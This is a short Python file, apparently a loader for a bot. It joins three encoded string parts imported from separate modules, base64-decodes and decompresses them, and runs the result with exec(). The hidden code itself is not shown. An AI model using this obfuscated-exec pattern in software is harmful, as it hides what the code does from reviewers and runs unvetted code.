import zlib, base64
from bot_z1 import PART as P1
from bot_z2 import PART as P2
from bot_z3 import PART as P3
exec(zlib.decompress(base64.b64decode(P1 + P2 + P3)), globals())
